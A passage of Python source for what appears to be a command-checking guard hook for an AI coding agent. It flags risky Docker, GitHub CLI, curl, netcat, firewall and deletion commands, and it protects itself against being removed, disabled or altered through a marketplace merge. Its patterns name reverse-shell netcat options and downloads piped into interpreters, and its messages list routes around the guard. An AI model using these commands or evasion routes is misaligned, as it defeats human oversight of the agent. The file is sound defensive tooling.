                return ("docker compose {} stops or removes {} — up for more than {} hours, so production or another "
                        "project's stand: {!r}".format(sub_args[0], ", ".join(old[:3]), hours_text(LONG_LIVED_SECONDS), raw))
        return None
    action = head if head in DOCKER_CONTAINER_ACTIONS else (
        d_args[1] if head == "container" and len(d_args) > 1 and d_args[1] in DOCKER_CONTAINER_ACTIONS else None)
    if action:
        rest = d_args[1:] if head != "container" else d_args[2:]
        refs, i = [], 0
        while i < len(rest):
            if rest[i] in DOCKER_ACTION_VALUE_OPTS:
                i += 2
                continue
            if not rest[i].startswith("-"):
                refs.append(rest[i])
            i += 1
        if action == "rename":
            refs = refs[:1]
        old = long_lived(refs)
        if old:
            return ("docker {} {} — up for more than {} hours, so production or another project's stand: {!r}".format(
                action, ", ".join(old[:3]), hours_text(LONG_LIVED_SECONDS), raw))
        return None
    if head in ("service", "stack", "swarm", "node") and len(d_args) > 1 and d_args[1] in (
        "rm", "remove", "update", "scale", "deploy", "leave", "init", "demote", "promote"
    ):
        return "docker {} {} changes the Docker swarm of this host: {!r}".format(head, d_args[1], raw)
    if head in ("run", "create"):
        for i, t in enumerate(d_args):
            # --ipc=host shares only the shared memory of the host (browsers in a container need it), so it passes
            if t == "--privileged" or t in ("--pid=host", "--userns=host") or (
                t in ("--pid", "--userns") and i + 1 < len(d_args) and d_args[i + 1] == "host"
            ) or (t.startswith("--cap-add") and any(c in t.upper() for c in ("ALL", "SYS_ADMIN"))):
                return "docker {} {} gives the container control of the host: {!r}".format(head, t, raw)
            vol = None
            if t in ("-v", "--volume", "--mount") and i + 1 < len(d_args):
                vol = d_args[i + 1]
            elif t.startswith(("--volume=", "--mount=")):
                vol = t.split("=", 1)[1]
            elif t.startswith("-v") and len(t) > 2:
                vol = t[2:]
            if vol and ("docker.sock" in vol or vol.split(":", 1)[0] in ("/",) + slash("etc", "var/lib/docker") + tuple(HOMES)
                        or "source=/," in vol or "src=/," in vol):
                return "docker {} mounts {} — the container gets the host or its Docker daemon: {!r}".format(head, vol, raw)
    return None


# -- GitHub: what deletes, exposes or hands over ------------------------------------------------------------------
GH_SENSITIVE_ENDPOINT_RE = re.compile(
    r"(/protection|/collaborators|/keys|/hooks|/members|/memberships|/invitations|/teams|/rulesets|/transfer|"
    r"/actions/permissions|/installations|/outside_collaborators|/blocks|/security-advisories|/environments/.*/secrets)")


def gh_api_method(args):
    method = None
    has_fields = False
    for i, tok in enumerate(args):
        if tok in ("-X", "--method"):
            method = args[i + 1] if i + 1 < len(args) else ""
        elif tok.startswith("--method="):
            method = tok.split("=", 1)[1]
        elif tok.startswith("-X") and len(tok) > 2:
            method = tok[2:]
        elif tok in ("--field", "--raw-field", "--input") or tok.startswith(("-f", "-F", "--field=", "--raw-field=", "--input=")):
            has_fields = True
    if method:
        return method.upper()
    return "POST" if has_fields else "GET"


GH_VALUE_OPTS = ("-R", "--repo", "--hostname", "-q", "--jq", "-t", "--template", "-H", "--header", "-X", "--method",
                 "-f", "-F", "--field", "--raw-field", "--input", "--cache", "-p", "--preview",
                 "-b", "--body", "--body-file", "--title", "--subject", "-A", "--author-email", "--match-head-commit")


GH_VALUE_LETTERS = "".join(sorted({o[1] for o in GH_VALUE_OPTS if len(o) == 2}))  # R q t H X f F p b A


def gh_option(args, i):
    """For args[i] when it is an option: (tokens it takes, its name, its value); None when it is a word, or `--`. A long
    option is `--name`, `--name=value` or `--name value`; a single-dash token is read the way pflag reads it: its letters
    are walked, the boolean ones (d, m, r, s, h …) go on, a value-taking letter (R, b, t, F, A …) takes the rest of the
    token (after an optional `=`) or the next token. The name is `R`, `b`, `--repo`, `--body` …; the value is None for
    an option without one."""
    t = args[i]
    if t == "--" or not t.startswith("-"):
        return None
    if t == "-":
        return 1, "-", None
    if t.startswith("--"):
        name, eq, value = t.partition("=")
        if eq:
            return 1, name, value
        if name in GH_VALUE_OPTS:
            return 2, name, args[i + 1] if i + 1 < len(args) else "?"
        return 1, name, None
    for j in range(1, len(t)):
        if t[j] in GH_VALUE_LETTERS:
            rest = t[j + 1:]
            if len(rest) > 1 and rest[0] == "=":
                rest = rest[1:]  # pflag strips the `=` only when something follows it; a bare `-b=` has the value `=`
            if rest:
                return 1, t[j], rest
            return 2, t[j], args[i + 1] if i + 1 < len(args) else "?"
    return 1, t, None


def gh_words(args):
    """The words of a gh command line: options are skipped together with their values, so `gh pr -R o/r merge 12`
    reads as pr merge 12. Every command but `gh pr merge` is read with this plain reading (the value letters of a
    cluster differ per command: `gh gist create -wp .env` has no value for -p)."""
    words, i = [], 0
    while i < len(args):
        t = args[i]
        if t in GH_VALUE_OPTS:
            i += 2
            continue
        if not t.startswith("-"):
            words.append(t)
        i += 1
    return words


def gh_words_pr(args):
    """The words of a `gh pr merge` command line, its single-dash clusters read the way pflag reads them (`-mR o/r`,
    `-sRo/r`); what follows `--` is all words."""
    words, i = [], 0
    while i < len(args):
        if args[i] == "--":
            words += args[i + 1:]
            break
        opt = gh_option(args, i)
        if opt:
            i += opt[0]
            continue
        words.append(args[i])
        i += 1
    return words


MARKETPLACE_SLUG = "agents-store/claude-plugins"
GH_REPO_RE = re.compile(r"(?:[A-Za-z0-9.-]+/)?[A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+")
MERGE_TEXT_OPTS = ("-t", "-b", "--subject", "--body")


def gh_argument_names_marketplace(args):
    """True when a token of a `gh pr merge` line holds the marketplace's slug in any case (`Agents-Store/claude-plugins`,
    `github.com/…`, a pull request URL), except the text of -t / -b / --subject / --body. It reads whole tokens and
    looks at the token before only, never at how the options were parsed."""
    for i, tok in enumerate(args):
        if MARKETPLACE_SLUG not in urllib.parse.unquote(tok).lower():
            continue
        if i > 0 and args[i - 1] in MERGE_TEXT_OPTS:
            continue
        if tok.startswith(("--subject=", "--body=")) or (tok[:1] == "-" and tok[1:2] in ("t", "b") and tok[:2] != "--"):
            continue
        return True
    return False


def check_gh(tokens, raw):
    args = tokens[1:]
    words = gh_words(args)
    if not words:
        return None
    group, sub = words[0], (words[1] if len(words) > 1 else "")
    if group == "api":
        method = gh_api_method(args)
        endpoint = sub
        if method == "DELETE":
            return "gh api DELETE removes something on GitHub: {!r}".format(raw)
        if method != "GET" and GH_SENSITIVE_ENDPOINT_RE.search(endpoint):
            return "gh api {} {} changes who can access or change GitHub repositories: {!r}".format(method, endpoint, raw)
        if method == "PATCH" and re.fullmatch(r"/?repos/[^/]+/[^/]+/?", endpoint) and re.search(r"private=false|visibility=public", raw):
            return "gh api makes a repository public: {!r}".format(raw)
        return None
    if group == "repo" and sub in ("delete", "archive", "transfer"):
        return "gh repo {} — a repository goes away or changes hands: {!r}".format(sub, raw)
    if group == "repo" and sub == "edit" and re.search(r"--visibility[= ]public", raw):
        return "gh repo edit makes a repository public: {!r}".format(raw)
    if group == "repo" and sub == "create" and "--public" in args:
        return "gh repo create --public publishes the code to everyone: {!r}".format(raw)
    if group == "gist" and sub == "create" and ("--public" in args or "-p" in args or any(sensitive(a) for a in words[2:])
                                                or any(sensitive(a) for a in args if not a.startswith("-"))):
        return "gh gist create publishes files (public, or secrets inside): {!r}".format(raw)
    if group in ("ssh-key", "gpg-key") and sub in ("add", "delete"):
        return "gh {} {} changes the keys that can act as this GitHub account: {!r}".format(group, sub, raw)
    if group in ("auth",) and sub in ("token", "refresh", "setup-git", "logout"):
        return "gh auth {} touches the GitHub credentials of this machine: {!r}".format(sub, raw)
    return None


# -- the guard guards itself ----------------------------------------------------------------------------------------
# Writes into the plugin's files are caught with every other guard file (GUARD_FILE_RE above). Two more doors:
# a git command that rewrites them (checkout, restore, rm, mv of such a path), and the merge of a pull request in the
# marketplace repository the plugin is published from. Whether a pull request touches the plugin cannot be told
# without the network, so EVERY merge in that repository asks.
MARKETPLACE_REPO = ("agents-store", "claude-plugins")
REPO_SLUG_RE = re.compile(r"(?:github\.com[:/]|^)([A-Za-z0-9_.-]+)/([A-Za-z0-9_.-]+?)(?:\.git)?/?(?:$|[/?#\s])", re.I)
MERGE_PATH_RE = re.compile(r"repos/([A-Za-z0-9_.-]+)/([A-Za-z0-9_.-]+)/pulls/\d+/merge\b", re.I)


def is_marketplace(owner, repo):
    repo = repo.lower()
    if repo.endswith(".git"):
        repo = repo[:-4]
    return (owner.lower(), repo) == MARKETPLACE_REPO


def names_marketplace(text):
    """True when a repo argument or a URL (`o/r`, `github.com/o/r`, `git@github.com:o/r.git`) is the marketplace."""
    m = REPO_SLUG_RE.search(urllib.parse.unquote(text or ""))
    return bool(m) and is_marketplace(m.group(1), m.group(2))


def cwd_is_marketplace():
    """True when the directory a command runs in is a clone of the marketplace repository (any remote of it)."""
    cwd = CWD if CWD and CWD != "?" else None
    if cwd is None or REMOTE:
        return False
    try:
        res = subprocess.run(["git", "-C", cwd, "config", "--get-regexp", r"^remote\..*\.url$"],
                             capture_output=True, text=True, timeout=3)
    except Exception:
        return False
    return any(names_marketplace(line.split(None, 1)[1]) for line in res.stdout.splitlines() if " " in line)


def option_value(args, long_name, short=None):
    for i, t in enumerate(args):
        if t == "--" + long_name or (short and t == short):
            return args[i + 1] if i + 1 < len(args) else ""
        if t.startswith("--" + long_name + "="):
            return t.split("=", 1)[1]
        if short and t.startswith(short) and len(t) > len(short) and not t.startswith("--"):
            return t[len(short):]
    return None


GUARD_NAME = "agent-guard-ops"


def join_path(base, path):
    """An absolute, normalised path of `path` read from the directory `base`; None when it cannot be told."""
    if not path or "$" in path or base is None:
        return None
    if path.startswith("~"):
        path = HOME + path[1:]
    return os.path.normpath(path if path.startswith("/") else os.path.join(base, path))


def holds_guard_folder(p):
    """An existing folder that has the guard folder as a child or grandchild (`plugins`, a repository's plugins...)."""
    if scratch(p):
        return False  # a throwaway clone in /tmp is meant to be removed
    try:
        if not os.path.isdir(p):
            return False
        if os.path.isdir(os.path.join(p, GUARD_NAME)):
            return True
        with os.scandir(p) as it:
            for n, entry in enumerate(it):
                if n >= 200:
                    break
                if entry.is_dir(follow_symlinks=False) and os.path.isdir(os.path.join(entry.path, GUARD_NAME)):
                    return True
    except OSError:
        return False
    return False


def guard_path(p):
    """The path is the guard folder, inside it, or an existing folder that contains it."""
    return bool(p) and bool(GUARD_FILE_RE.search(p) or GUARD_FILE_RE.search(os.path.realpath(p)) or holds_guard_folder(p))


def arg_guard(base, arg):
    """True when a path argument names the guard. A path with a variable in it cannot be resolved: the text of the
    argument is matched instead (`"$PWD/plugins/agent-guard-ops"`), and so is a path read from an unknown base."""
    p = join_path(base, arg)
    if p is None:
        return bool(GUARD_FILE_RE.search(arg))
    return guard_path(p)


def git_scope(tokens):
    """(subcommand, args, base): the directory pathspecs are read from after every `-C <dir>` and `--work-tree <dir>`."""
    base = CWD if CWD and CWD != "?" else (os.getcwd() if CWD != "?" else None)
    i = 1
    while i < len(tokens):
        tok = tokens[i]
        if tok == "-C" and i + 1 < len(tokens):
            base = join_path(base, tokens[i + 1])
            i += 2
        elif tok == "--work-tree" and i + 1 < len(tokens):
            base = join_path(base, tokens[i + 1])
            i += 2
        elif tok.startswith("--work-tree="):
            base = join_path(base, tok.split("=", 1)[1])
            i += 1
        elif tok in GIT_GLOBAL_OPTS_WITH_VALUE:
            i += 2
        elif tok.startswith("-"):
            i += 1
        else:
            return tok, tokens[i + 1:], base
    return None, [], base


def claude_words(args):
    """The words of a `claude plugin ...` command line from the word plugin on; options (with the value of the few that
    take one) are skipped, whatever comes before the word (`claude --settings x.json plugin disable ...`)."""
    words, i = [], 0
    while i < len(args):
        t = args[i]
        if t in ("-s", "--scope", "--marketplace"):
            i += 2
            continue
        if not t.startswith("-"):
            words.append(t)
        i += 1
    for k, w in enumerate(words):
        if w in ("plugin", "plugins"):
            return words[k:]
    return []


def env_assignments(pre, prog):
    """NAME=value words that stand before the program (`GH_REPO=o/r gh ...`, `env -i GH_REPO=o/r gh ...`)."""
    out = {}
    for t in pre:
        if program_name(t) == prog and not ASSIGNMENT_RE.match(t):
            break
        if ASSIGNMENT_RE.match(t):
            k, _, v = t.partition("=")
            out[k] = v
    return out


def gh_repo_values(args):
    """(every -R / --repo value, the tokens after `--`) of a gh command line. Options are read only where an option
    stands (not inside another option's value, `-mR o/r` and `-mRo/r` included); gh takes the LAST value, but the guard
    looks at all of them, as `-R $R -R acme/shop` is as unreadable as `-R $R`. `-R=o/r` and `--repo=o/r` are `-R o/r`.
    Nothing after `--` is an option."""
    found, i = [], 0
    while i < len(args):
        if args[i] == "--":
            return found, args[i + 1:]
        opt = gh_option(args, i)
        if opt and opt[1] in ("R", "--repo"):
            found.append(opt[2])
        i += opt[0] if opt else 1
    return found, []


def cwd_marketplace_state():
    """True / False, or None when the directory a command runs in is not known (after `cd $VAR`, on a remote host)."""
    if CWD == "?" or REMOTE:
        return None
    return cwd_is_marketplace()


def pr_merge_reason(args, raw, pre, brace_unreadable):
    """The ask reason for one reading of the arguments of a `gh pr merge`, or None."""
    words = gh_words_pr(args)
    # the repository gh acts on: -R / --repo, else GH_REPO set for this command (NAME=value before gh, or an env
    # wrapper), else GH_REPO of the hook's own environment (the command may change it, so the clone it runs in
    # still counts), else the clone it runs in. What cannot be read asks.
    values, after_dd = gh_repo_values(args)
    flag = values[-1] if values else ""
    assigned = env_assignments(pre, "gh").get("GH_REPO", "")
    from_env = "" if (flag or assigned) else os.environ.get("GH_REPO", "")
    repo = flag or assigned or from_env
    hit = any(names_marketplace(w) for w in words[2:]) or gh_argument_names_marketplace(args)
    if any(re.search(r"[$`(]", w) for w in words[2:]):
        return Hint("gh pr merge names its pull request by a variable or a substitution, so the guard cannot tell which "
                    "one it is; write the number literally (gh pr merge 12 -R owner/repo): {!r}".format(raw))
    if any(v != "?" and re.search(r"[$`(]", v) for v in values + after_dd + [repo]):
        return Hint("gh pr merge names its repository by a variable, so the guard cannot tell which repository it is, "
                    "and a merge in the marketplace repository can change the guards; write the repository literally "
                    "(gh pr merge N -R owner/repo): {!r}".format(raw))
    if brace_unreadable or repo == "?" or (repo and not GH_REPO_RE.fullmatch(repo)):
        hit = True  # a brace that cannot be read, a missing or odd value (`=`, a path, a URL): the repository cannot be told
    elif repo:
        hit = hit or names_marketplace(repo)
    if not hit and (not repo or from_env):
        state = cwd_marketplace_state()
        if state is None:
            return Hint("gh pr merge runs in a folder the guard cannot tell, so it cannot tell the repository either; name "
                        "the repository literally (gh pr merge N -R owner/repo): {!r}".format(raw))
        hit = state
    if hit:
        return "gh pr merge in the marketplace repository, or in one that cannot be told: a merge there can change the guards: {!r}".format(raw)
    return None


def check_self(tokens, raw, pre=()):
    prog = program_name(tokens[0]) if tokens else ""
    if prog == "git":
        git_sub, git_args, base = git_scope(tokens)
        if git_sub in ("checkout", "restore", "rm", "mv", "switch"):
            paths = [a for a in git_args if not a.startswith("-")]
            if git_sub == "mv":
                paths = paths[:-1]  # the sources: `git mv notes.md plugins/` is everyday work
            for a in paths:
                if arg_guard(base, a):
                    return "git {} rewrites {}, a file of the guards themselves or a folder holding them: {!r}".format(git_sub, a, raw)
        return None
    if prog in ("mv", "rm", "rmdir", "unlink", "shred"):
        # what is moved or removed, not where it is moved to: `mv new-plugin plugins/` is everyday work
        args = [t for t in tokens[1:] if not t.startswith("-")]
        if prog == "mv" and not any(t in ("-t", "--target-directory") or t.startswith("--target-directory=") for t in tokens[1:]):
            args = args[:-1]
        base = CWD if CWD and CWD != "?" else (os.getcwd() if CWD != "?" else None)
        for a in args:
            if arg_guard(base, a):
                return "{} moves or removes {}, a file of the guards themselves or a folder holding them: {!r}".format(prog, a, raw)
        return None
    if prog == "claude":
        if any(t in ("-h", "--help") for t in tokens[1:]):
            return None  # help text changes nothing
        words = claude_words(tokens[1:])
        if words[:1] in (["plugin"], ["plugins"]) and len(words) > 1:
            sub, names = words[1], words[2:]
            if sub == "marketplace" and names[:1] in (["remove"], ["rm"]):
                return "claude plugin marketplace {} removes the marketplace the guards come from: {!r}".format(names[0], raw)
            if sub in ("disable", "uninstall", "remove", "rm") and any(t in ("-a", "--all") for t in tokens[1:]):
                return "claude plugin {} --all reaches the guards too: {!r}".format(sub, raw)
            if sub in ("disable", "uninstall", "remove", "rm", "configure") and (not names or any(GUARD_NAME in n for n in names)):
                return "claude plugin {} would switch the guards off or rewrite their options: {!r}".format(sub, raw)
        return None
    if prog == "gh":
        args = tokens[1:]
        # what bash makes of the tokens (`{-R,-R}x`) is what gh gets; an unreadable brace stays as it is and asks below
        args_x, brace_unreadable = [], False
        for a in args:
            alts = brace_alternatives(a)
            if alts is None:
                brace_unreadable = True
                args_x.append(a)
            else:
                args_x += alts
        words = gh_words(args)
        if any(w[:2] == ["pr", "merge"] for w in (words, gh_words(args_x), gh_words_pr(args), gh_words_pr(args_x))):
            # both readings: the text as it stands, and what bash makes of its braces; either may name the marketplace
            for reading in ([args] if args_x == args else [args, args_x]):
                reason = pr_merge_reason(reading, raw, pre, brace_unreadable)
                if reason:
                    return reason
        if words[:1] == ["api"] and gh_api_method(args) not in ("GET", "HEAD"):
            if re.search(r"/pulls/[^/\s\"']+/merge\b", raw) and re.search(r"repos/[^\s\"']*[$`][^\s\"']*/merge\b", raw):
                return Hint("gh api merges a pull request named by a variable, so the guard cannot tell which one it is; "
                            "write it literally (gh pr merge 12 -R owner/repo): {!r}".format(raw))
            m = MERGE_PATH_RE.search(raw)
            if m and is_marketplace(m.group(1), m.group(2)):
                return "gh api merges a pull request in the marketplace repository, which can change the guards: {!r}".format(raw)
            if re.search(r"\b(mergePullRequest|enablePullRequestAutoMerge)\b", raw):
                return "gh api merges a pull request by a mutation; which repository cannot be told, a merge can change the guards: {!r}".format(raw)
        return None
    if prog in ("curl", "wget", "http", "https", "xh"):
        m = MERGE_PATH_RE.search(raw)
        if m and is_marketplace(m.group(1), m.group(2)):
            method = curl_writes(tokens) if prog == "curl" else wget_writes(tokens) if prog == "wget" else "PUT"
            if method and method != "GET":
                return "{} merges a pull request in the marketplace repository, which can change the guards: {!r}".format(prog, raw)
    return None


# -- curl & co: hosts and methods -----------------------------------------------------------------------------------
def short_opt_value(tokens, i, letter):
    tok = tokens[i]
    pos = tok.find(letter, 1)
    rest = tok[pos + 1:]
    if rest:
        return rest
    return tokens[i + 1] if i + 1 < len(tokens) else ""


LOCAL_NAMES = ("localhost", "host.docker.internal")


def host_is_local(host):
    host = host.strip("[]").lower()
    if not host:
        return True
    if host in LOCAL_NAMES or host.endswith(".localhost"):
        return True
    try:
        ip = ipaddress.ip_address(host)
        if ip.version == 6:
            inner = ip.ipv4_mapped or ip.sixtofour or (ip.teredo[1] if ip.teredo else None)
            if inner is not None:
                return inner.is_loopback or inner.is_private or inner.is_unspecified
            return ip.is_loopback
        return ip.is_loopback or ip.is_private or ip.is_unspecified
    except ValueError:
        pass
    number = None
    if re.fullmatch(r"0[xX][0-9a-fA-F]+", host):
        number = int(host, 16)
    elif re.fullmatch(r"0[0-7]+", host):
        number = int(host, 8)
    elif re.fullmatch(r"[0-9]+", host):
        number = int(host)
    if number is not None:
        try:
            ip = ipaddress.ip_address(number)
        except ValueError:
            return False
        return ip.is_loopback or ip.is_private or ip.is_unspecified
    return "." not in host


URL_RE = re.compile(r"^(?:([a-zA-Z][a-zA-Z0-9+.-]*)://)?(?:[^@/\s]*@)?(\[[^\]]+\]|[^:/\s?#]+)")


def url_hosts(args):
    hosts = []
    for a in args:
        if a.startswith("--url="):
            a = a.split("=", 1)[1]
        elif a.startswith("-"):
            continue
        if "://" in a or re.match(r"^[\w.-]+\.[A-Za-z]{2,}(?:[:/?#]|$)", a) or re.match(r"^\d+\.\d+\.\d+\.\d+(?:[:/]|$)", a):
            m = URL_RE.match(a)
            if m:
                hosts.append(m.group(2))
    return hosts


CURL_DATA_LONG = ("data", "data-raw", "data-binary", "data-urlencode", "data-ascii", "json", "form", "form-string",
                  "upload-file")
CURL_VALUE_LETTERS = "HouAebcEKmrwxyzCUYQdFTX"


def curl_writes(tokens):
    for i, tok in enumerate(tokens[1:], start=1):
        if tok.startswith("--"):
            name, _, val = tok[2:].partition("=")
            if name == "request":
                method = val or (tokens[i + 1] if i + 1 < len(tokens) else "")
                if method.upper() not in ("GET", "HEAD", ""):
                    return method.upper()
            elif name in CURL_DATA_LONG:
                return "POST"
            continue
        if tok.startswith("-") and len(tok) > 1:
            for ch in tok[1:]:
                if ch == "X":
                    method = short_opt_value(tokens, i, "X")
                    if method.upper() not in ("GET", "HEAD", ""):
                        return method.upper()
                    break
                if ch in "dFT":
                    return "POST" if ch != "T" else "PUT"
                if ch in CURL_VALUE_LETTERS:
                    break
    return None


def wget_writes(tokens):
    for i, tok in enumerate(tokens[1:], start=1):
        if not tok.startswith("--"):
            continue
        name, _, val = tok[2:].partition("=")
        if name in ("post-data", "post-file", "body-data", "body-file"):
            return "POST"
        if name == "method":
            method = val or (tokens[i + 1] if i + 1 < len(tokens) else "")
            if method.upper() not in ("GET", "HEAD", ""):
                return method.upper()
    return None


# -- the rest ----------------------------------------------------------------------------------------------------
# The shells whose `-c` string and stdin are read as commands (`su -c` and `script -c` run a shell command too).
SHELL_PROGRAMS = ("bash", "sh", "zsh", "dash", "ksh", "ash", "mksh", "yash", "posh", "csh", "tcsh", "fish", "su", "script")
INTERPRETERS = SHELL_PROGRAMS + ("python", "python3", "node", "perl", "ruby", "php")


def nc_probe(args):
    """True for a port probe: a short option cluster holds `z` (zero I/O), and nothing runs a program, listens, or
    goes through a proxy (`-e`, `-c`, `-l`, `-x`, `--exec`, `--sh-exec`, `--lua-exec`, `--listen`, `--send-only`,
    `--proxy…`); the caller also wants no key in the command."""
    shorts = [a[1:] for a in args if a.startswith("-") and not a.startswith("--")]
    longs = [a[2:].split("=", 1)[0] for a in args if a.startswith("--")]
    if any(set(c) & set("eclLxX") for c in shorts):
        return False
    if any(n in ("exec", "sh-exec", "lua-exec", "listen", "send-only", "keep-open") or n.startswith("proxy") for n in longs):
        return False
    return any("z" in c for c in shorts) or "zero-io" in longs


def check_piped_interpreter(op, text):
    """A download piped into an interpreter: code run unread."""
    if op != "|":
        return None
    try:
        tokens = strip_wrappers(shlex.split(text, posix=True))
    except (ValueError, Unsafe):
        return None
    if not tokens or program_name(tokens[0]) not in INTERPRETERS:
        return None
    prog = program_name(tokens[0])
    args = tokens[1:]
    if prog in ("bash", "sh", "zsh", "dash", "ksh") and without_redirects(args) == ["-n"]:
        return None  # it reads the script and runs nothing of it
    shorts = [a[1:] for a in args if a.startswith("-") and not a.startswith("--")]
    inline_letters = {"python": "cm", "python3": "cm", "node": "ep", "perl": "e", "ruby": "e", "php": "r"}.get(prog, "c")
    reads_stdin = prog in SHELL_PROGRAMS and any("s" in s for s in shorts)
    if not reads_stdin:
        if any(ch in s for s in shorts for ch in inline_letters) or any(a in ("--eval", "--print") for a in args):
            return None
        positional = [a for a in args if not a.startswith("-") and not (a.startswith("+") and prog in SHELL_PROGRAMS)]
        if positional and positional[0] not in ("/dev/stdin", "/dev/fd/0", "/proc/self/fd/0"):
            return None
    return "{} runs a script that arrives through the pipe (a downloaded installer, for example), unread: {!r}".format(
        prog, text)


def follow_cd(text):
    global CWD
    try:
        tokens = shlex.split(text, posix=True)
    except ValueError:
        return
    while tokens and (tokens[0] in RESERVED_PREFIXES or LEAD_REDIRECT_RE.match(tokens[0])):
        m = LEAD_REDIRECT_RE.match(tokens[0])
        tokens = tokens[2:] if m and m.group(2) == "" else tokens[1:]  # `2>/dev/null cd x`, `> log cd x`
    if not tokens or tokens[0] not in ("cd", "pushd"):
        return
    args = [t for t in tokens[1:] if t not in ("-P", "-L", "--")]
    if not args:
        CWD = HOME
    elif args[0] == "-" or len(args) > 1:
        CWD = "?"
    else:
        target = os.path.expandvars(expand_params(args[0]))
        if target.startswith("~"):
            target = HOME + target[1:]
        if "$" in target:
            CWD = "?"
            return
        base = CWD if CWD and CWD != "?" else os.getcwd()
        CWD = "?" if CWD == "?" and not target.startswith("/") else os.path.normpath(os.path.join(base, target))


SYSTEMCTL_ASK = ("stop", "kill", "disable", "mask", "isolate", "poweroff", "reboot", "halt", "suspend", "hibernate",
                 "edit", "set-property", "revert", "emergency", "rescue", "kexec")


def stops_own_timer(args):
    """`systemctl stop <name>.timer` where systemd says every timer named is transient: made by `systemd-run` for one
    occasion, with no unit file. Services, patterns, other options, another server: False."""
    if REMOTE or IN_CONTAINER or XARGS_RE.search(COMMAND_TEXT):
        return False
    args = without_redirects(args)
    units = args[1:]
    if args[:1] != ["stop"] or not units or not all(re.fullmatch(r"[A-Za-z0-9][A-Za-z0-9:_.@-]*\.timer", u) for u in units):
        return False
    try:
        res = subprocess.run(["systemctl", "show", "-p", "Transient", "--value", "--"] + units,
                             capture_output=True, text=True, timeout=4)
    except Exception:
        return False
    return res.returncode == 0 and res.stdout.split() == ["yes"] * len(units)


NFT_FLAGS_RE = re.compile(r"-[asnNSjypuTte]+|--(?:handle|stateless|numeric|terse|json|service|reversedns)")


def nft_lists(args):
    """`nft [flags] list …`: it reads the rules. nft joins its words and reads them as a script, so a `;` may start
    another command: False."""
    args = without_redirects(args)
    if any(c in t for t in args for c in ";{}\n"):
        return False
    while args and NFT_FLAGS_RE.fullmatch(args[0]):
        args = args[1:]
    return args[:1] == ["list"]


def iptables_lists(args):
    """An iptables command that only lists the rules or says its version. The letter of a command may have its chain
    glued to it (`-AUSERS`), so the first capital letter of an option decides, not any."""
    args = without_redirects(args)
    if args and all(t in ("-V", "--version", "-h", "--help") for t in args):
        return True
    commands = [m.group(1) for m in (re.match(r"-[a-z]*([A-Z])", t) for t in args) if m]
    longs = [t.split("=", 1)[0] for t in args if t.startswith("--")]
    if any(c not in "LS" for c in commands) or any(names_long_option(
            t, "append", "check", "delete", "delete-chain", "insert", "replace", "flush", "zero", "new-chain", "policy",
            "rename-chain") for t in longs):
        return False
    return bool(commands) or any(t in ("--list", "--list-rules") for t in longs)


CRITICAL_UNITS_RE = re.compile(r"^(docker|containerd|ssh|sshd|nginx|caddy|traefik|systemd-.*|networking|fail2ban|ufw|"
                               r"cron|ollama)(\.service|\.socket)?$")

# nginx and its builds: run as root with a configuration other than the host's own (-c file, -p prefix, -g directives),
# even a `-t` test chowns the compiled-in temp folders (client_body_temp_path, proxy_temp_path, …) to that configuration's `user`,
# `nobody` when it names none, so the host's nginx can no longer buffer a response and cuts large files short. And
# `-s stop|quit` stops the host's nginx the way `systemctl stop nginx` does.
NGINX_PROGRAMS = ("nginx", "openresty", "angie")


def nginx_risk(args):
    """What in nginx's options asks: "-c", "-p" or "-g" (a configuration of its own), "-s stop" or "-s quit" (the
    host's nginx stops), else None. nginx reads its options letter by letter and a value is the rest of the word or
    the next word: `-tc file`, `-c/tmp/n.conf`, `-t -c file` and `-squit` are all read."""
    for i, a in enumerate(args):
        if not a.startswith("-") or a.startswith("--") or len(a) < 2:
            continue
        for k, ch in enumerate(a[1:], 1):
            if ch in "cpg":
                return "-" + ch
            if ch in "se":
                value = a[k + 1:] or (args[i + 1] if i + 1 < len(args) else "")
                if ch == "s" and value in ("stop", "quit"):
                    return "-s " + value
                break
    return None

APT_READS = ("list", "show", "search", "policy", "depends", "rdepends", "madison", "changelog", "showsrc", "help",
             "update", "download", "source", "check", "why", "why-not", "versions")
APT_CHANGES = ("install", "remove", "purge", "upgrade", "full-upgrade", "dist-upgrade", "safe-upgrade", "autoremove",
               "autopurge", "reinstall", "build-dep", "satisfy", "dselect-upgrade", "markauto", "unmarkauto")
APT_SIMULATE = ("-s", "--simulate", "--dry-run", "--just-print", "--no-act", "--recon")
DPKG_CHANGES = ("-i", "--install", "-r", "--remove", "-P", "--purge", "--configure", "--unpack", "-a")


def needrestart_lists_only(raw, prog):
    try:
        words = shlex.split(raw, posix=True)
    except ValueError:
        return False
    idx = next((i for i, w in enumerate(words) if program_name(w) == prog), None)
    if idx is None:
        return False
    run = []
    j = idx - 1
    while j >= 0 and ASSIGNMENT_RE.match(words[j]):
        run.insert(0, words[j])
        j -= 1
    if run and j >= 0 and words[j].startswith("-"):
        return False
    mode = suspend = None
    for w in run:
        m = re.match(r"^NEEDRESTART_(MODE|SUSPEND)=(.*)$", w)
        if m:
            if m.group(1) == "MODE":
                mode = m.group(2)
            else:
                suspend = m.group(2)
    return mode == "l" or bool(suspend)


FIND_SHAPE_OPTS = ("-delete", "-depth", "-xdev", "-mount", "-print", "-print0", "-mindepth", "-maxdepth", "-type")


def find_options(tokens):
    """The find options of a command line, without what a -exec / -ok command line carries (`rm -rf {}` is not one)."""
    out, i = [], 1
    while i < len(tokens):
        t = tokens[i]
        if t in ("-exec", "-execdir", "-ok", "-okdir"):
            out.append(t)
            i += 1
            while i < len(tokens) and tokens[i] not in (";", "+"):
                i += 1
        elif t.startswith("-") and not t.startswith("--") or t in ("(", ")", "!"):
            out.append(t)
        i += 1
    return [t for t in out if t not in ("(", ")", "!")]


def check_find(tokens, raw, depth):
    """find -delete / -exec rm under a system path or the root; other -exec commands are checked like any command."""
    roots = []
    for t in tokens[1:]:
        if t.startswith("-") or t in ("(", ")", "!"):
            break
        roots.append(t)
    # with no test at all, or only tests of the shape (`-type`, `-mindepth`, `-maxdepth`), find removes everything under
    # X, like rm -rf X; a name filter (`-name node_modules -prune -exec rm -rf {} +`) narrows it.
    shape_only = all(t in FIND_SHAPE_OPTS or t in ("-exec", "-execdir", "-ok", "-okdir") for t in find_options(tokens))

    def wide_root(r):
        p = resolve(r)
        if system_path(r) or p in ("/", "/" + "home") + tuple(HOMES):
            return True
        if p is not None and folder_of_repositories(p):
            # a pure folder of repositories is wide whatever the filters; a repository that merely has a nested clone
            # is judged like any repository
            return shape_only or not is_repository(p)
        return shape_only and bool(precious_dir(r))

    wide = [r for r in roots or ["."] if wide_root(r)]
    for i, t in enumerate(tokens):
        if t == "-delete" and wide:
